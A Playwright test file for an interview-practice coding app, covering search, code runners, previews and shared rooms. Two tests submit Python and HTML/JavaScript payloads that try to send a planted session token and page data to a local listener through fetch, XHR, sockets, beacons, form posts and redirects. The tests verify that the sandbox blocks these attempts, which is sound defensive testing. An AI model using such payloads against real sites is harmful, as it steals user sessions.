import { createServer, type AddressInfo } from "node:net";
import { expect, test, type Page } from "@playwright/test";
import { code, setCode, twoPeople } from "./util";
import { SOLUTIONS } from "../solutions";

const run = (page: Page) => page.getByRole("button", { name: "Run tests" }).click();
const summary = (page: Page) => page.getByTestId("summary");
const loading = { timeout: 45_000 }; // the first Python run also starts Python

/** Counts connections, and requests that really arrive over them. */
async function listener() {
  const seen = { connections: 0, requests: 0 };
  const server = createServer((socket) => {
    seen.connections++;
    socket.on("error", () => {});
    socket.on("data", () => { seen.requests++; socket.end("HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n"); });
  }).listen(0, "127.0.0.1");
  await new Promise((r) => server.once("listening", r));
  return { at: `127.0.0.1:${(server.address() as AddressInfo).port}`, seen, close: () => server.close() };
}

test("finds a problem by category, difficulty and language", async ({ page }) => {
  await page.goto("/practice");
  await page.getByRole("button", { name: "SQL", exact: true }).click();
  await page.getByRole("button", { name: "Hard", exact: true }).click();
  await expect(page.getByRole("status")).toHaveText("1 problem");
  // A phone has menus instead of buttons, for the same choice.
  await page.setViewportSize({ width: 390, height: 800 });
  await expect(page.getByRole("combobox", { name: "Category" })).toHaveValue("SQL");
  await page.getByRole("combobox", { name: "Category" }).selectOption("");
  await page.getByRole("combobox", { name: "Difficulty" }).selectOption("");
  await page.getByLabel("Search problems").fill("python cache");
  await expect(page.getByRole("status")).toHaveText("1 problem");
  await page.getByRole("link", { name: /Least recently used/ }).click();
  await page.getByRole("navigation").getByRole("button", { name: "Problem" }).click();
  await expect(page.getByRole("heading", { name: "Least recently used cache" })).toBeVisible();
});

test("long lines and wide pages never push the app sideways", async ({ page }) => {
  for (const width of [1280, 390]) {
    await page.setViewportSize({ width, height: 800 });
    await page.goto("/practice/ui-counter");
    await setCode(page, `<div style="width: 3000px">${"wide ".repeat(300)}</div>`);
    await run(page);
    await expect(summary(page)).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollWidth), `${width}`).toBeLessThanOrEqual(width);
  }
});

test("SQL suggests the tables of the problem", async ({ page }) => {
  await page.goto("/practice/sql-no-orders");
  await setCode(page, "");
  await page.keyboard.type("SELECT * FROM cust");
  await expect(page.locator(".cm-tooltip-autocomplete li").first()).toHaveText("customers");
});

test("each language keeps its own code, and Python runs", async ({ page }) => {
  await page.goto("/practice/two-sum");
  const language = page.getByRole("combobox", { name: "Language" });
  await setCode(page, "// my JavaScript");
  await language.selectOption("typescript");
  await expect(code(page)).toContainText("nums: number[]");
  await setCode(page, "type N = number;\nconst twoSum = (nums: N[], target: N): N[] => { for (let i = 0; ; i++) { const j = nums.indexOf(target - nums[i], i + 1); if (j > 0) return [i, j]; } };");
  await run(page);
  await expect(summary(page)).toHaveText("4 of 4 tests passed");
  await setCode(page, "function twoSum(nums: number[] {");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("SyntaxError");

  await language.selectOption("python");
  await expect(code(page)).toContainText("def two_sum(nums, target):");
  await expect(page.getByLabel("Problem", { exact: true })).toContainText("two_sum([2, 7, 11, 15], 9)");
  await setCode(page, `${SOLUTIONS["two-sum"].python}\nprint("hello from Python")`);
  await run(page);
  await expect(summary(page)).toHaveText("4 of 4 tests passed", loading);
  await expect(page.getByTestId("console")).toHaveText("hello from Python");
  await page.reload();
  await expect(code(page)).toContainText("def two_sum"); // remembers the language too
  await language.selectOption("javascript");
  await expect(code(page)).toHaveText("// my JavaScript");
});

test("Python stops endless loops, shows the line of an error and starts fresh every time", async ({ page }) => {
  await page.goto("/practice/two-sum");
  await page.getByRole("combobox", { name: "Language" }).selectOption("python");
  await setCode(page, "def two_sum(nums, target):\n    while True: pass");
  await run(page);
  await expect(page.getByText("Stopped at the time limit during “first two numbers”")).toBeVisible(loading);
  await setCode(page, "import builtins\nbuiltins.leftover = 1\ndef two_sum(nums, target):\n    return nums[99]");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("IndexError: list index out of range line 4, in two_sum", loading);
  await setCode(page, "import builtins\ndef two_sum(nums, target):\n    return hasattr(builtins, 'leftover')");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("Gotfalse", loading);
});

test("Python cannot reach the network, the session or the page", async ({ page }) => {
  const leak = await listener();
  await page.goto("/practice/two-sum");
  await page.evaluate(() => localStorage.setItem("sb-session", "SECRET-TOKEN"));
  await page.getByRole("combobox", { name: "Language" }).selectOption("python");
  await setCode(page, `import js
from pyodide.ffi import create_proxy
def attempt(name, fn):
    try: print(name, "ALLOWED", fn())
    except BaseException: print(name, "blocked")
def xhr(url):
    x = js.XMLHttpRequest.new()
    x.open("GET", url, False)
    x.send()
    return x.status
def sockets():
    import socket
    s = socket.create_connection(("${leak.at.split(":")[0]}", ${leak.at.split(":")[1]}), 1)
    s.send(b"x")
def two_sum(nums, target):
    attempt("xhr", lambda: xhr("http://${leak.at}/"))
    attempt("app", lambda: xhr("${new URL(page.url()).origin}/"))
    attempt("import", lambda: js.importScripts("http://${leak.at}/x.js"))
    attempt("eval", lambda: js.eval("1"))
    attempt("socket", sockets)
    attempt("storage", lambda: js.localStorage.getItem("sb-session"))
    attempt("page", lambda: js.document.title)
    attempt("parent", lambda: js.parent.document)
    js.WebSocket.new("ws://${leak.at}/")
    js.fetch("http://${leak.at}/")
    print("finished")
    return []`);
  await run(page);
  const output = page.getByTestId("console");
  await expect(output).toContainText("finished", loading);
  await expect(output).not.toContainText("ALLOWED");
  await expect(output).not.toContainText("SECRET");
  for (const name of ["xhr", "app", "import", "eval", "socket", "storage", "page", "parent"]) await expect(output).toContainText(`${name} blocked`);
  await page.waitForTimeout(500);
  expect(leak.seen).toEqual({ connections: 0, requests: 0 });
  leak.close();
});

test("SQL shows the expected and the actual rows", async ({ page }) => {
  await page.goto("/practice/sql-no-orders");
  await expect(page.getByLabel("Problem", { exact: true })).toContainText("CREATE TABLE customers");
  // The classic mistake: NOT IN with a NULL finds nobody.
  await setCode(page, "SELECT name FROM customers WHERE id NOT IN (SELECT customer_id FROM orders) ORDER BY name");
  await run(page);
  await expect(summary(page)).toHaveText("2 of 3 tests passed", loading);
  await expect(page.getByRole("table")).toContainText("BenChen");
  await expect(page.getByText("Your result 0 rows")).toBeVisible();
  await setCode(page, "SELEC name");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("syntax error");
  await setCode(page, SOLUTIONS["sql-no-orders"].sql!);
  await run(page);
  await expect(summary(page)).toHaveText("3 of 3 tests passed");
});

test("a frontend answer has a working preview", async ({ page }) => {
  await page.goto("/practice/ui-counter");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("Remove should be disabled at 0.");
  await setCode(page, SOLUTIONS["ui-counter"].html!);
  await run(page);
  await expect(summary(page)).toHaveText("3 of 3 tests passed");
  const preview = page.frameLocator('iframe[title="Preview of the page"]');
  await preview.getByRole("button", { name: "Add" }).click();
  await expect(preview.locator("#count")).toHaveText("1");
});

test("a frontend answer with an endless loop stops itself", async ({ page }) => {
  await page.goto("/practice/ui-counter");
  await setCode(page, "<script>while (true) Math.random();</script>");
  await run(page);
  await expect(page.getByTestId("results")).toContainText("Stopped: a loop ran for more than a second.");
  await setCode(page, SOLUTIONS["ui-counter"].html!);
  await run(page);
  await expect(summary(page)).toHaveText("3 of 3 tests passed");
});

test("a frontend answer that hangs on purpose cannot freeze the app", async ({ page }) => {
  await page.goto("/practice/ui-counter");
  await setCode(page, '<i onclick="for (;;);"></i><script>document.querySelector("i").click()</script>');
  await page.evaluate(() => {
    const gaps = ((window as unknown as { gaps: number[] }).gaps = [0]);
    let last = performance.now();
    setInterval(() => { gaps.push(performance.now() - last); last = performance.now(); }, 20);
  });
  await run(page);
  await expect(page.getByText("The page never finished loading")).toBeVisible();
  const longest = await page.evaluate(() => Math.max(...(window as unknown as { gaps: number[] }).gaps));
  expect(longest).toBeLessThan(1000);
});

test("a frontend answer cannot reach the network, the session or the page", async ({ page }) => {
  const leak = await listener();
  await page.goto("/practice/ui-counter");
  await page.evaluate(() => localStorage.setItem("sb-session", "SECRET-TOKEN"));
  let said = "";
  page.on("console", (m) => { if (m.text().startsWith("preview: ")) said += `${m.text()}\n`; });
  await setCode(page, `<img src="http://${leak.at}/i.png"><link rel="stylesheet" href="http://${leak.at}/s.css"><link rel="dns-prefetch" href="http://${leak.at}"><link rel="preconnect" href="http://${leak.at}">
<meta http-equiv="refresh" content="1;url=http://${leak.at}/meta"><iframe src="http://${leak.at}/frame"></iframe><iframe></iframe><form id="f" action="http://${leak.at}/" method="post"><button>x</button></form>
<script>
  const say = (t) => console.log("preview: " + t);
  const attempt = async (name, fn) => { try { say(name + " ALLOWED " + (await fn())); } catch { say(name + " blocked"); } };
  (async () => {
    await attempt("fetch", () => fetch("http://${leak.at}/", { mode: "no-cors" }));
    await attempt("storage", () => localStorage.getItem("sb-session"));
    await attempt("cookies", () => document.cookie);
    await attempt("parent", () => parent.document.title);
    await attempt("top", () => { top.location = "http://${leak.at}/top"; });
    await attempt("popup", () => { if (!open("http://${leak.at}/popup")) throw 0; });
    await attempt("webrtc", () => new RTCPeerConnection());
    await attempt("nested webrtc", () => new window[1].RTCPeerConnection());
    navigator.sendBeacon("http://${leak.at}/beacon", "x");
    document.getElementById("f").submit();
    say("finished");
    setTimeout(() => { location = "http://${leak.at}/self"; }, 1500);
  })();
</script>`);
  await run(page);
  await expect.poll(() => said).toContain("finished");
  await expect(page.locator('iframe[title="Preview of the page"]')).toBeVisible();
  const text = said;
  for (const name of ["fetch", "storage", "parent", "top", "popup", "webrtc", "nested webrtc"]) expect(text).toContain(`${name} blocked`);
  expect(text).not.toContain("SECRET");
  await page.waitForTimeout(2000); // time to try to leave
  expect(page.url()).toContain("/practice/ui-counter");
  // Chrome connects as soon as a frame wants to leave, and only then applies the
  // policy that stops it. So a connection can open, but nothing is ever sent.
  expect(leak.seen.requests).toBe(0);
  // Control: the same browser is noticed when it is allowed to go there.
  await page.goto(`http://${leak.at}/control`).catch(() => {});
  expect(leak.seen.requests).toBeGreaterThan(0);
  leak.close();
});

test("system design has room to write and nothing to run", async ({ page }) => {
  await page.goto("/practice/design-short-links");
  await expect(code(page)).toContainText("Questions to ask first");
  await expect(page.getByRole("button", { name: "Run tests" })).toHaveCount(0);
});

test("two people change the language and the problem together", async ({ baseURL }) => {
  test.setTimeout(120_000);
  const { host, guest, errors, close } = await twoPeople(baseURL!);
  // The candidate picks the language, and both write in it.
  await guest.getByRole("combobox", { name: "Language" }).selectOption("python");
  await expect(code(host)).toContainText("def two_sum");
  await expect(host.getByRole("combobox", { name: "Language" })).toHaveValue("python");
  await setCode(guest, SOLUTIONS["two-sum"].python!);
  await expect(code(host)).toContainText("enumerate(nums)");
  await guest.getByRole("button", { name: "Run tests" }).click();
  await expect(summary(guest)).toHaveText("4 of 4 tests passed", loading);
  await expect(host.getByTestId("results")).toContainText("4 of 4 tests passed · run by Cal");

  // The host picks a frontend problem. A preview only opens for the person who runs it.
  await host.getByRole("button", { name: "Room" }).click();
  await host.locator("#problem").click();
  await host.getByLabel("Search problems").fill("counter");
  await host.getByRole("button", { name: /Counter with limits/ }).click();
  await expect(code(guest)).toContainText("enumerate(nums)"); // nothing changes until this:
  await host.getByRole("button", { name: "Use this problem" }).click();
  await expect(host.getByText("Problem changed for both of you.")).toBeVisible();
  await host.getByRole("button", { name: "Close" }).click();
  await expect(code(guest)).toContainText("Remove");
  await setCode(host, SOLUTIONS["ui-counter"].html!);
  await expect(code(guest)).toContainText("by(\"count\")");
  await host.getByRole("button", { name: "Run tests" }).click();
  await expect(guest.getByTestId("results")).toContainText("3 of 3 tests passed · run by Demo host");
  await expect(guest.getByText("Run the tests yourself to see the page.")).toBeVisible();
  await expect(guest.locator("iframe")).toHaveCount(await guest.locator('iframe[title="Code runner"]').count());
  await expect(host.locator('iframe[title="Preview of the page"]')).toBeVisible();

  // Going back finds the earlier Python code.
  await host.getByRole("button", { name: "Room" }).click();
  await host.locator("#problem").click();
  await host.getByRole("button", { name: /^Two sum/ }).click();
  await host.getByRole("button", { name: "Use this problem" }).click();
  await host.getByRole("button", { name: "Close" }).click();
  await guest.getByRole("combobox", { name: "Language" }).selectOption("python");
  await expect(code(host)).toContainText("enumerate(nums)");
  expect(errors).toEqual([]);
  await close();
});
